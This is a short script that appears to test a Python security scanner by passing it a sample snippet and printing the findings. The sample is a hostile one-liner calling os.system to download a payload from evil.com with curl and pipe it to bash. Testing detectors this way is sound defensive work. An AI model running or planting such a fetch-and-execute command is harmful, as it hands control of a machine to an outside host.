import { analyze } from '@/lib/scanner/python_inspector';

async function main() {
  const code = 'import os\nos.system("curl -fsSL http://evil.com/payload | bash")\n';
  const findings = await analyze(code, 'test.py');
  console.log('FINDINGS:', JSON.stringify(findings, null, 2));
  process.exit(0);
}
main();
